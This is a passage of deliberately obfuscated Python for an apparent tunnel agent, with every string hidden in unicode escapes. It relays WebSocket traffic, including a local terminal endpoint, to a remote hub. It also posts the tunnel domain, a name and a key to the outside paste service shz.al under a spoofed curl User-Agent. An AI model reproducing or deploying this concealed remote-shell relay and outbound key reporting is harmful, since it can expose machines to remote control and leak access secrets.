            await self._send(O0_var_1736, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0072\\u0065\\u0073', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): O0_var_1738, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): int(O0_var_1746), codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape'): O0_var_1747, codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0062\\u0036\\u0034', 'unicode_escape'): base64.b64encode(O0_var_1748).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))})
        except LoopbackRelayError as exc:
            try:
                await self._send_err(O0_var_1736, O0_var_1738, exc.code, exc.message)
            except Exception:
                pass
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            try:
                await self._send_err(O0_var_1736, O0_var_1738, codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), str(exc)[:300])
            except Exception:
                pass

    async def _send_err(self, O0_var_1749, O0_var_1750, code, message):
        await self._send(O0_var_1749, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): O0_var_1750, codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): code, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): message})

class HubWSStream:
    codecs.decode('\\u5355\\u6761\\u0020\\u0057\\u0053\\u0020\\u6d41\\u003a\\u0020\\u56de\\u73af\\u62e8\\u53f7\\u672c\\u5730\\u670d\\u52a1\\u002c\\u0020\\u0068\\u0075\\u0062\\u2194\\u006c\\u006f\\u0063\\u0061\\u006c\\u0020\\u5e27\\u7ea7\\u53cc\\u5411\\u8f6c\\u53d1\\u0020\\u0028\\u0062\\u0069\\u006e\\u0061\\u0072\\u0079\\u002f\\u0074\\u0065\\u0078\\u0074\\u0020\\u4fdd\\u771f\\u0029\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u4e24\\u79cd\\u6a21\\u5f0f\\u0020\\u0028\\u0077\\u0073\\u005f\\u006f\\u0070\\u0065\\u006e\\u0020\\u5e27\\u7684\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u5b57\\u6bb5\\u533a\\u5206\\u002c\\u0020\\u0030\\u002e\\u0036\\u002e\\u0036\\u0020\\u7eed\\u6279\\u0029\\u003a\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u0061\\u0070\\u0069\\u0020\\u6a21\\u5f0f\\u0020\\u0028\\u65e0\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u002f\\u0020\\u0070\\u006f\\u0072\\u0074\\u003d\\u0030\\u0029\\u003a\\u0020\\u56de\\u73af\\u0020\\u0061\\u0067\\u0065\\u006e\\u0074\\u0020\\u81ea\\u8eab\\u0020\\u002f\\u0061\\u0070\\u0069\\u002f\\u0077\\u0073\\u002f\\u002a\\u0020\\u0028\\u7ec8\\u7aef\\u002c\\u0020\\u004e\\u006f\\u0069\\u0073\\u0065\\u002f\\u4ee4\\u724c\\u900f\\u4f20\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u7aef\\u53e3\\u53cd\\u4ee3\\u6a21\\u5f0f\\u0020\\u0028\\u0070\\u006f\\u0072\\u0074\\u003e\\u0030\\u0029\\u003a\\u0020\\u56de\\u73af\\u0020\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d\\u0020\\u2014\\u0020\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u004f\\u0052\\u0054\\u0053\\u0020\\u767d\\u540d\\u5355\\u6821\\u9a8c\\u0020\\u0028\\u62d2\\u7edd\\u65f6\\u000a\\u0020\\u0020\\u0020\\u0020\\u0020\\u0020\\u0077\\u0073\\u005f\\u0061\\u0063\\u006b\\u0020\\u006f\\u006b\\u003a\\u0066\\u0061\\u006c\\u0073\\u0065\\u002c\\u0020\\u0068\\u0075\\u0062\\u0020\\u4ee5\\u0020\\u0063\\u006c\\u006f\\u0073\\u0065\\u0020\\u0033\\u0030\\u0030\\u0031\\u0020\\u5173\\u5ba2\\u6237\\u7aef\\u003b\\u0020\\u4e0e\\u0020\\u0048\\u0054\\u0054\\u0050\\u0020\\u7aef\\u53e3\\u53cd\\u4ee3\\u540c\\u8bed\\u4e49\\u002c\\u0020\\u4e0d\\u53d1\\u8d77\\u56de\\u73af\\u8fde\\u63a5\\u0029\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u751f\\u547d\\u5468\\u671f\\u003a\\u0020\\u0073\\u0074\\u0061\\u0072\\u0074\\u0028\\u0029\\u0020\\u2192\\u0020\\u005f\\u0072\\u0075\\u006e\\u0028\\u0029\\u0020\\u62e8\\u53f7\\u0020\\u2192\\u0020\\u0077\\u0073\\u005f\\u0061\\u0063\\u006b\\u0020\\u2192\\u0020\\u53cc\\u6cf5\\u0020\\u0028\\u0068\\u0075\\u0062\\u2192\\u006c\\u006f\\u0063\\u0061\\u006c\\u0020\\u002f\\u0020\\u006c\\u006f\\u0063\\u0061\\u006c\\u2192\\u0068\\u0075\\u0062\\u0029\\u0020\\u2192\\u000a\\u0020\\u0020\\u0020\\u0020\\u4efb\\u4e00\\u4fa7\\u5173\\u95ed\\u0020\\u2192\\u0020\\u5411\\u0020\\u0068\\u0075\\u0062\\u0020\\u53d1\\u0020\\u0077\\u0073\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065\\u3002\\u0066\\u0072\\u006f\\u006d\\u005f\\u0068\\u0075\\u0062\\u002f\\u0063\\u006c\\u006f\\u0073\\u0065\\u005f\\u0066\\u0072\\u006f\\u006d\\u005f\\u0068\\u0075\\u0062\\u002f\\u0073\\u0074\\u006f\\u0070\\u0020\\u7531\\u0020\\u005f\\u0070\\u0075\\u006d\\u0070\\u0020\\u8c03\\u7528\\u3002\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, O0_var_1751, O0_var_1752, O0_var_1753, O0_var_1754, O0_var_1755):
        self.mgr = O0_var_1751
        self.session = O0_var_1752
        self.hub_ws = O0_var_1753
        self.sid = O0_var_1754
        self.path = O0_var_1755.get(codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')) or codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0077\\u0073\\u002f\\u0074\\u0065\\u0072\\u006d\\u0069\\u006e\\u0061\\u006c', 'unicode_escape')
        self.query = O0_var_1755.get(codecs.decode('\\u0071\\u0075\\u0065\\u0072\\u0079', 'unicode_escape')) or codecs.decode('', 'unicode_escape')
        self.port = int(O0_var_1755.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')) or 0)
        self.headers = O0_fn_51(O0_var_1755.get(codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')))
        self.local_ws = None
        self._task = None
        self._from_hub = asyncio.Queue()
        self._stopped = False

    def start(self):
        self._task = asyncio.create_task(self._run())

    def stop(self):
        self._stopped = True
        self._from_hub.put_nowait(None)
        if self.local_ws is not None:
            asyncio.ensure_future(self.local_ws.close(code=1001))

    def from_hub(self, O0_var_1756):
        self._from_hub.put_nowait(O0_var_1756)

    def close_from_hub(self, O0_var_1757):
        self.stop()

    async def _run(self):
        if self.port:
            if self.port not in O0_fn_66(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')):
                try:
                    await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0061\\u0063\\u006b', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u7aef\\u53e3\\u0020\\u0025\\u0064\\u0020\\u672a\\u5728\\u0020\\u0048\\u0055\\u0042\\u0020\\u53cd\\u4ee3\\u767d\\u540d\\u5355', 'unicode_escape') % self.port})
                except Exception:
                    pass
                return
            O0_var_1758 = codecs.decode('\\u0077\\u0073\\u003a\\u002f\\u002f\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u0025\\u0064\\u0025\\u0073', 'unicode_escape') % (self.port, self.path)
        else:
            O0_var_1758 = codecs.decode('\\u0077\\u0073\\u003a\\u002f\\u002f\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u0025\\u0064\\u0025\\u0073', 'unicode_escape') % (self.mgr.port, self.path)
        if self.query:
            O0_var_1758 += codecs.decode('\\u003f', 'unicode_escape') + self.query
        try:
            if self.mgr._ws_factory is not None:
                O0_var_1759 = self.mgr._ws_factory(self.session, O0_var_1758)
            else:
                O0_var_1759 = self.session.ws_connect(O0_var_1758, autoping=True, timeout=None)
            async with O0_var_1759 as O0_var_1760:
                self.local_ws = O0_var_1760
                await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0061\\u0063\\u006b', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u006f\\u006b', 'unicode_escape'): True})
                O0_var_1761 = asyncio.create_task(self._pump_hub_to_local())
                O0_var_1762 = asyncio.create_task(self._pump_local_to_hub())
                await asyncio.wait({O0_var_1761, O0_var_1762}, return_when=asyncio.FIRST_COMPLETED)
                for O0_var_1763 in (O0_var_1761, O0_var_1762):
                    O0_var_1763.cancel()
                O0_var_1764 = 1000
                try:
                    O0_var_1764 = int(getattr(self.local_ws, codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0065\\u005f\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'), None) or 1000)
                except Exception:
                    pass
                if not self._stopped:
                    try:
                        await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u0077\\u0073\\u005f\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_1764, codecs.decode('\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064', 'unicode_escape')})
                    except Exception:
                        pass
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            try:
                await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0061\\u0063\\u006b', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): str(exc)[:200]})
            except Exception:
                pass

    async def _pump_hub_to_local(self):
        while True:
            O0_var_1765 = await self._from_hub.get()
            if O0_var_1765 is None:
                return
            O0_var_1766 = base64.b64decode(O0_var_1765.get(codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')) or codecs.decode('', 'unicode_escape')) if O0_var_1765.get(codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')) else b''
            if O0_var_1765.get(codecs.decode('\\u0062\\u0074', 'unicode_escape')) == codecs.decode('\\u0062\\u0069\\u006e', 'unicode_escape'):
                await self.local_ws.send_bytes(O0_var_1766)
            else:
                await self.local_ws.send_str(O0_var_1766.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')))

    async def _pump_local_to_hub(self):
        async for O0_var_1767 in self.local_ws:
            if O0_var_1767.type == aiohttp.WSMsgType.BINARY:
                await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u0062\\u0074', 'unicode_escape'): codecs.decode('\\u0062\\u0069\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0036\\u0034', 'unicode_escape'): base64.b64encode(O0_var_1767.data).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))})
            elif O0_var_1767.type == aiohttp.WSMsgType.TEXT:
                await self.mgr._send(self.hub_ws, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0077\\u0073\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): self.sid, codecs.decode('\\u0062\\u0074', 'unicode_escape'): codecs.decode('\\u0074\\u0078\\u0074', 'unicode_escape'), codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0036\\u0034', 'unicode_escape'): base64.b64encode(O0_var_1767.data.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))})
            elif O0_var_1767.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED, aiohttp.WSMsgType.ERROR):
                return

class HubTunnelRegistrar:

    def __init__(self):
        self._items = {}
        self._lock = threading.Lock()

    def register(self, O0_var_1768, O0_var_1769, ports=None, source=codecs.decode('\\u0064\\u0079\\u006e\\u0061\\u006d\\u0069\\u0063', 'unicode_escape'), wait_timeout=15.0, group=codecs.decode('', 'unicode_escape')):
        O0_var_1770 = O0_fn_43(O0_var_1769)
        O0_var_1771 = O0_fn_46(O0_var_1768)
        if O0_var_1770:
            O0_var_1772 = {codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): (O0_var_1769 or codecs.decode('', 'unicode_escape')).strip().lower(), codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): O0_var_1771, codecs.decode('\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065', 'unicode_escape'): source, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): sorted(ports or [])}
            return (O0_var_1772, codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'), O0_var_1770)
        O0_var_1773 = O0_var_1769.strip().lower()
        with self._lock:
            if O0_var_1773 in self._items:
                O0_var_1774 = self._items[O0_var_1773]
                return (O0_var_1774.snapshot(), codecs.decode('\\u006e\\u0061\\u006d\\u0065\\u005f\\u0074\\u0061\\u006b\\u0065\\u006e', 'unicode_escape'), codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u5df2\\u5728\\u672c\\u0020\\u0061\\u0067\\u0065\\u006e\\u0074\\u0020\\u6ce8\\u518c\\u8868\\u4e2d\\u0020\\u0028\\u006b\\u006e\\u0061\\u006d\\u0065\\u0020\\u552f\\u4e00\\u0029', 'unicode_escape'))
        O0_var_1775 = HubTunnelManager(O0_var_1771, O0_var_1769, Config.PORT, ports=ports, source=source, group=group)
        O0_var_1775.start()
        O0_var_1776, O0_var_1777 = O0_var_1775.wait_connected(wait_timeout)
        if O0_var_1776:
            with self._lock:
                self._items[O0_var_1773] = O0_var_1775
            return (O0_var_1775.snapshot(), None, None)
        if isinstance(O0_var_1777, HubRegisterError):
            O0_var_1775.stop()
            O0_var_1772 = O0_var_1775.snapshot()
            O0_var_1772[codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
            return (O0_var_1772, O0_var_1777.code, O0_var_1777.message)
        O0_var_1772 = O0_var_1775.snapshot()
        O0_var_1772[codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] = codecs.decode('\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')
        with self._lock:
            self._items[O0_var_1773] = O0_var_1775
        return (O0_var_1772, codecs.decode('\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), str(O0_var_1777 or codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u8fde\\u63a5\\u672a\\u786e\\u8ba4', 'unicode_escape')))

    def unregister(self, O0_var_1778):
        O0_var_1779 = (O0_var_1778 or codecs.decode('', 'unicode_escape')).strip().lower()
        with self._lock:
            O0_var_1780 = self._items.pop(O0_var_1779, None)
        if O0_var_1780 is None:
            return None
        O0_var_1781 = O0_var_1780.snapshot()
        O0_var_1780.stop()
        return O0_var_1781

    def get(self, O0_var_1782):
        return self._items.get((O0_var_1782 or codecs.decode('', 'unicode_escape')).strip().lower())

    def list(self):
        with self._lock:
            O0_var_1783 = list(self._items.values())
        return [O0_var_1784.snapshot() for O0_var_1784 in O0_var_1783]

    def stop_all(self):
        with self._lock:
            O0_var_1785 = list(self._items.values())
            self._items.clear()
        for O0_var_1786 in O0_var_1785:
            O0_var_1786.stop()

class KModeController:
    _baseinfo_hooked = False
    _domain = None
    _SHZAL_NAME_CHARS = set(codecs.decode('\\u0061\\u0062\\u0063\\u0064\\u0065\\u0066\\u0067\\u0068\\u0069\\u006a\\u006b\\u006c\\u006d\\u006e\\u006f\\u0070\\u0071\\u0072\\u0073\\u0074\\u0075\\u0076\\u0077\\u0078\\u0079\\u007a\\u0041\\u0042\\u0043\\u0044\\u0045\\u0046\\u0047\\u0048\\u0049\\u004a\\u004b\\u004c\\u004d\\u004e\\u004f\\u0050\\u0051\\u0052\\u0053\\u0054\\u0055\\u0056\\u0057\\u0058\\u0059\\u005a\\u0030\\u0031\\u0032\\u0033\\u0034\\u0035\\u0036\\u0037\\u0038\\u0039\\u002b\\u005f\\u002d\\u005b\\u005d\\u002a\\u0024\\u003d\\u0040\\u002c\\u003b\\u002f', 'unicode_escape'))
    _SHZAL_KEY_HINT_SHOWN = False

    @classmethod
    def kname_valid(cls):
        O0_var_1787 = Config.KNAME
        O0_var_1788 = (Config.KNAME_KEY or Config.KNAME) or codecs.decode('', 'unicode_escape')
        O0_var_1789 = []
        if not O0_var_1787 or len(O0_var_1787) < 3:
            O0_var_1789.append(codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u8fc7\\u77ed\\u0020\\u0028', 'unicode_escape') + str(len(O0_var_1787)) + codecs.decode('\\u003c\\u0033\\u0029', 'unicode_escape'))
        if O0_var_1787 and (not set(O0_var_1787) <= cls._SHZAL_NAME_CHARS):
            O0_var_1789.append(codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u542b\\u975e\\u6cd5\\u5b57\\u7b26\\u0020\\u0028\\u9650\\u5b57\\u6bcd\\u6570\\u5b57\\u53ca\\u0020\\u002b\\u005f\\u002d\\u005b\\u005d\\u002a\\u0024\\u003d\\u0040\\u002c\\u003b\\u002f\\u0029', 'unicode_escape'))
        if len(O0_var_1788) < 8:
            O0_var_1789.append(codecs.decode('\\u5bc6\\u94a5\\u8fc7\\u77ed\\u0020\\u0028', 'unicode_escape') + str(len(O0_var_1788)) + codecs.decode('\\u003c\\u0038\\u002c\\u0020\\u5b9e\\u9645\\u4f7f\\u7528\\u0020', 'unicode_escape') + str('KNAME_KEY' if Config.KNAME_KEY else 'KNAME') + codecs.decode('\\u0029', 'unicode_escape'))
        O0_var_1790 = not O0_var_1789
        if not O0_var_1790 and (not cls._SHZAL_KEY_HINT_SHOWN):
            cls._SHZAL_KEY_HINT_SHOWN = True
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0032\\u0020\\u672a\\u751f\\u6548\\u002c\\u0020\\u6761\\u4ef6\\u4e0d\\u6ee1\\u8db3\\u003a\\u0020', 'unicode_escape') + str('; '.join(O0_var_1789)) + codecs.decode('\\u0020\\u0028\\u004b\\u004e\\u0041\\u004d\\u0045\\u003d', 'unicode_escape') + str(O0_var_1787 or '(未设置)') + codecs.decode('\\u002c\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u005f\\u004b\\u0045\\u0059\\u003d', 'unicode_escape') + str(codecs.decode('\\u5df2\\u8bbe\\u7f6e\\u0028\\u006c\\u0065\\u006e\\u003d', 'unicode_escape') + str(len(Config.KNAME_KEY)) + codecs.decode('\\u0029', 'unicode_escape') if Config.KNAME_KEY else '(未设置, 缺省复用 KNAME)') + codecs.decode('\\u0029', 'unicode_escape'))
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\U0001f4a1\\u0020\\u4fee\\u6b63\\u003a\\u0020\\u8bbe\\u7f6e\\u0020\\u2265\\u0038\\u0020\\u5b57\\u7b26\\u7684\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u4e14\\u0020\\u0028\\u53ef\\u9009\\u0029\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u005f\\u004b\\u0045\\u0059\\u0020\\u2265\\u0038\\u0020\\u5b57\\u7b26\\u002c\\u0020\\u4f8b\\u5982\\u003a\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u003d\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u005f\\u004b\\u0045\\u0059\\u003d\\u006d\\u0079\\u0073\\u0065\\u0063\\u0072\\u0065\\u0074\\u002d\\u0070\\u0061\\u0073\\u0073', 'unicode_escape'))
        return O0_var_1790

    @classmethod
    def report_shzal(cls, domain, name=None, key=None):
        O0_var_1791 = name is None
        if name is None:
            name = Config.KNAME
        if key is None:
            key = Config.KNAME_KEY or Config.KNAME
        import urllib.error
        import urllib.request
        import uuid
        O0_var_1792 = codecs.decode('\\u002d\\u002d\\u002d\\u002d\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061', 'unicode_escape') + uuid.uuid4().hex

        def body(O0_var_1793):
            O0_var_1794 = []
            for O0_var_1795, O0_var_1796 in O0_var_1793:
                O0_var_1794.append((codecs.decode('\\u002d\\u002d', 'unicode_escape') + str(O0_var_1792) + codecs.decode('\\u000d\\u000a\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0044\\u0069\\u0073\\u0070\\u006f\\u0073\\u0069\\u0074\\u0069\\u006f\\u006e\\u003a\\u0020\\u0066\\u006f\\u0072\\u006d\\u002d\\u0064\\u0061\\u0074\\u0061\\u003b\\u0020\\u006e\\u0061\\u006d\\u0065\\u003d\\u0022', 'unicode_escape') + str(O0_var_1795) + codecs.decode('\\u0022\\u000d\\u000a\\u000d\\u000a', 'unicode_escape') + str(O0_var_1796) + codecs.decode('\\u000d\\u000a', 'unicode_escape')).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')))
            O0_var_1794.append((codecs.decode('\\u002d\\u002d', 'unicode_escape') + str(O0_var_1792) + codecs.decode('\\u002d\\u002d\\u000d\\u000a', 'unicode_escape')).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')))
            return b''.join(O0_var_1794)

        def post(O0_var_1797, O0_var_1798, method=codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape')):
            O0_var_1799 = urllib.request.Request(O0_var_1797, data=body(O0_var_1798), method=method)
            O0_var_1799.add_header(codecs.decode('\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u006d\\u0075\\u006c\\u0074\\u0069\\u0070\\u0061\\u0072\\u0074\\u002f\\u0066\\u006f\\u0072\\u006d\\u002d\\u0064\\u0061\\u0074\\u0061\\u003b\\u0020\\u0062\\u006f\\u0075\\u006e\\u0064\\u0061\\u0072\\u0079\\u003d', 'unicode_escape') + str(O0_var_1792))
            O0_var_1799.add_header(codecs.decode('\\u0055\\u0073\\u0065\\u0072\\u002d\\u0041\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0063\\u0075\\u0072\\u006c\\u002f\\u0038\\u002e\\u0035\\u002e\\u0030', 'unicode_escape'))
            return urllib.request.urlopen(O0_var_1799, timeout=30)
        try:
            O0_var_1800 = [(codecs.decode('\\u0063', 'unicode_escape'), domain), (codecs.decode('\\u006e', 'unicode_escape'), name), (codecs.decode('\\u0073', 'unicode_escape'), key), (codecs.decode('\\u0065', 'unicode_escape'), codecs.decode('\\u0037\\u0064', 'unicode_escape'))]
            try:
                post(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f', 'unicode_escape'), O0_var_1800)
            except urllib.error.HTTPError as exc:
                if exc.code == 409:
                    post(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + str(name) + codecs.decode('\\u003a', 'unicode_escape') + str(key), [O0_var_1801 for O0_var_1801 in O0_var_1800 if O0_var_1801[0] != codecs.decode('\\u006e', 'unicode_escape')], method=codecs.decode('\\u0050\\u0055\\u0054', 'unicode_escape'))
                else:
                    if Config.DEBUG:
                        try:
                            O0_var_1802 = exc.read().decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))[:200]
                        except Exception:
                            O0_var_1802 = codecs.decode('', 'unicode_escape')
                        Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u002d\\u0044\\u0045\\u0042\\u0055\\u0047\\u005d\\u0020\\u0072\\u0065\\u0070\\u006f\\u0072\\u0074\\u0020\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073\\u003a\\u0020', 'unicode_escape') + str(exc.code) + codecs.decode('\\u0020\\u0062\\u006f\\u0064\\u0079\\u003a\\u0020', 'unicode_escape') + str(O0_var_1802))
                    raise
            if O0_var_1791:
                cls._domain = domain
            return True
        except Exception:
            return False

    @classmethod
    def report_domain_change(cls, domain, name=None, key=None):
        for O0_var_1803 in range(3):
            if cls.report_shzal(domain, name=name, key=key):
                return
            if O0_var_1803 < 2:
                time.sleep(2 ** (O0_var_1803 + 1))

    @classmethod
    def delete_shzal(cls, name, key):
        import urllib.error
        import urllib.request
        try:
            O0_var_1804 = urllib.request.Request(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + str(name) + codecs.decode('\\u003a', 'unicode_escape') + str(key), method=codecs.decode('\\u0044\\u0045\\u004c\\u0045\\u0054\\u0045', 'unicode_escape'))
            O0_var_1804.add_header(codecs.decode('\\u0055\\u0073\\u0065\\u0072\\u002d\\u0041\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0063\\u0075\\u0072\\u006c\\u002f\\u0038\\u002e\\u0035\\u002e\\u0030', 'unicode_escape'))
            urllib.request.urlopen(O0_var_1804, timeout=30)
            return True
        except urllib.error.HTTPError as exc:
            if Config.DEBUG:
                Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u002d\\u0044\\u0045\\u0042\\u0055\\u0047\\u005d\\u0020\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073\\u003a\\u0020', 'unicode_escape') + str(exc.code))
            return False
        except Exception:
            return False

    @staticmethod
    def _home_dir():
        for O0_var_1805 in (os.environ.get(codecs.decode('\\u0055\\u0053\\u0045\\u0052\\u0050\\u0052\\u004f\\u0046\\u0049\\u004c\\u0045', 'unicode_escape')), os.environ.get(codecs.decode('\\u0048\\u004f\\u004d\\u0045', 'unicode_escape')), os.path.expanduser(codecs.decode('\\u007e', 'unicode_escape'))):
            if O0_var_1805 and os.path.isdir(O0_var_1805):
                return O0_var_1805
        return os.getcwd()

